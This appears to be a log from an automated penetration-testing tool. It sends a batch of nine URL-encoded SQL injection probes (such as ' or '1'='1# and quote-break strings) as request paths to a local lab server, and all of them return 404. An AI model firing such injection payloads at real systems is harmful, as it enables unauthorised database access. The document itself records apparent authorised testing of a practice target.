# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-2-3
- **Identifier**: password_closure_injection_bat
- **Call ID**: 3KtsyBKnUvkSU2Ika1WGCBg6vlF

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:32880
concurrent: 2
delay-seconds: 0
https: auto
max-body-size: 2048
method: POST
packet: ""
paths: |-
    x%27+or+%271%27%3D%271
    x%27+or+%271%27%3D%271%23
    x%22+or+%221%22%3D%221
    x%27%29+or+%28%271%27%3D%271
    x%27+or+1%3D1%23
    %27
    %22
    x%27
    x%27%29
redirect-times: 0
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 9
[info] Concurrency: 2, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [2/9] x%27+or+%271%27%3D%271%23 -> Status: 404, Size: 289 bytes
[info] [1/9] x%27+or+%271%27%3D%271 -> Status: 404, Size: 288 bytes
[info] [3/9] x%22+or+%221%22%3D%221 -> Status: 404, Size: 308 bytes
[info] [4/9] x%27%29+or+%28%271%27%3D%271 -> Status: 404, Size: 290 bytes
[info] [5/9] x%27+or+1%3D1%23 -> Status: 404, Size: 286 bytes
[info] [6/9] %27 -> Status: 404, Size: 277 bytes
[info] [7/9] %22 -> Status: 404, Size: 282 bytes
[info] [8/9] x%27 -> Status: 404, Size: 278 bytes
[info] [9/9] x%27%29 -> Status: 404, Size: 279 bytes
[info] === Batch Request Summary ===
[info] Total: 9, Success: 9, Filtered: 0, Errors: 0
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-2088351783.txt
[info] === Batch HTTP Request Results ===
Total Requests: 9
Successful: 9
Filtered: 0
Errors: 0

--- Request #2 ---
Path: x%27+or+%271%27%3D%271%23
Status: 404
Size: 289 bytes
HTTPS: false
Response:
HTTP/1.1 404 Not Found
Date: Mon, 14 Dec 2026 05:40:50 GMT
Server: Apache/2.4.25 (Debian)
Content-Type: text/html; charset=iso-8859-1
Content-Length: 289

<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">
<html><head>
<title>404 Not Found</title>
</head><body>
<h1>Not Found</h1>
<p>The requested URL /x'+or+'1'='1# was not found on this server.</p>
<hr>
<address>Apache/2.4.25 (Debian) Server at 127.0.0.1 Port 32880</address>
</body></html>


--- Request #1 ---
Path: x%27+or+%271%27%3D%271
Status: 404
Size: 288 bytes
HTTPS: false
Response:
HTTP/1.1 404 Not Found
Date: Mon, 14 Dec 2026 05:40:50 GMT
Server: Apache/2.4.25 (Debian)
Content-Type: text/html; charset=iso-8859-1
Content-Length: 288

<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">
<html><head>
<title>404 Not Found</title>
</head><body>
<h1>Not Found</h1>
<p>The requested URL /x'+or+'1'='1 was not found on this server.</p>
<hr>
<address>Apache/2.4.25 (Debian) Server at 127.0.0.1 Port 32880</address>
</body></html>


--- Request #3 ---
Path: x%22+or+%221%22%3D%221
Status: 404
Size: 308 bytes
HTTPS: false
Response:
HTTP/1.1 404 Not Found
Date: Mon, 14 Dec 2026 05:40:50 GMT
Server: Apache/2.4.25 (Debian)
Content-Type: text/html; charset=iso-8859-1
Content-Length: 308

<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">
<html><head>
<title>404 Not Found</title>
</head><body>
<h1>Not Found</h1>
<p>The requested URL /x&quot;+or+&quot;1&quot;=&quot;1 was not found on this server.</p>
<hr>
<address>Apache/2.4.25 (Debian) Server at 127.0.0.1 Port 32880</address>
</body></html>


--- Request #4 ---
Path: x%27%29+or+%28%271%27%3D%271
Status: 404
Size: 290 bytes
HTTPS: false
Response:
HTTP/1.1 404 Not Found
Date: Mon, 14 Dec 2026 05:40:50 GMT
Server: Apache/2.4.25 (Debian)
Content-Type: text/html; charset=iso-8859-1
Content-Length: 290

<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">
<html><head>
<title>404 Not Found</title>
</head><body>
<h1>Not Found</h1>
<p>The requested URL /x')+or+('1'='1 was not found on this server.</p>
<hr>
<address>Apache/2.4.25 (Debian) Server at 127.0.0.1 Port 32880</address>
</body></html>


--- Request #5 ---
Path: x%27+or+1%3D1%23
Status: 404
Size: 286 bytes
HTTPS: false
Response:
HTTP/1.1 404 Not Found
Date: Mon, 14 Dec 2026 05:40:50 GMT
Server: Apache/2.4.25 (Debian)
Content-Type: text/html; charset=iso-8859-1
Content-Length: 286

<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">
<html><head>
<title>404 Not Found</title>
</head><body>
<h1>Not Found</h1>
<p>The requested URL /x'+or+1=1# was not found on this server.</p>
<hr>
<address>Apache/2.4.25 (Debian) Server at 127.0.0.1 Port 32880</address>
</body></html>


--- Request #6 ---
Path: %27
Status: 404
Size: 277 bytes
HTTPS: false
Response:
HTTP/1.1 404 Not Found
Date: Mon, 14 Dec 2026 05:40:50 GMT
Server: Apache/2.4.25 (Debian)
Content-Type: text/html; charset=iso-8859-1
Content-Length: 277

<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">
<html><head>
<title>404 Not Found</title>
</head><body>
<h1>Not Found</h1>
<p>The requested URL /' was not found on this server.</p>
<hr>
<address>Apache/2.4.25 (Debian) Server at 127.0.0.1 Port 32880</address>
</body></html>


--- Request #7 ---
Path: %22
Status: 404
Size: 282 bytes
HTTPS: false
Response:
HTTP/1.1 404 Not Found
Date: Mon, 14 Dec 2026 05:40:50 GMT
Server: Apache/2.4.25 (Debian)
Content-Type: text/html; charset=iso-8859-1
Content-Length: 282

<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">
<html><head>
<title>404 Not Found</title>
</head><body>
<h1>Not Found</h1>
<p>The requested URL /&quot; was not found on this server.</p>
<hr>
<address>Apache/2.4.25 (Debian) Server at 127.0.0.1 Port 32880</address>
</body></html>


--- Request #8 ---
Path: x%27
Status: 404
Size: 278 bytes
HTTPS: false
Response:
HTTP/1.1 404 Not Found
Date: Mon, 14 Dec 2026 05:40:50 GMT
Server: Apache/2.4.25 (Debian)
Content-Type: text/html; charset=iso-8859-1
Content-Length: 278

<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">
<html><head>
<title>404 Not Found</title>
</head><body>
<h1>Not Found</h1>
<p>The requested URL /x' was not found on this server.</p>
<hr>
<address>Apache/2.4.25 (Debian) Server at 127.0.0.1 Port 32880</address>
</body></html>


--- Request #9 ---
Path: x%27%29
Status: 404
Size: 279 bytes
HTTPS: false
Response:
HTTP/1.1 404 Not Found
Date: Mon, 14 Dec 2026 05:40:50 GMT
Server: Apache/2.4.25 (Debian)
Content-Type: text/html; charset=iso-8859-1
Content-Length: 279

<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">
<html><head>
<title>404 Not Found</title>
</head><body>
<h1>Not Found</h1>
<p>The requested URL /x') was not found on this server.</p>
<hr>
<address>Apache/2.4.25 (Debian) Server at 127.0.0.1 Port 32880</address>
</body></html>



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 2      x%27+or+%271%27%3D%271%23                          404      289       
[info] 1      x%27+or+%271%27%3D%271                             404      288       
[info] 3      x%22+or+%221%22%3D%221                             404      308       
[info] 4      x%27%29+or+%28%271%27%3D%271                       404      290       
[info] 5      x%27+or+1%3D1%23                                   404      286       
[info] 6      %27                                                404      277       
[info] 7      %22                                                404      282       
[info] 8      x%27                                               404      278       
[info] 9      x%27%29                                            404      279       
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
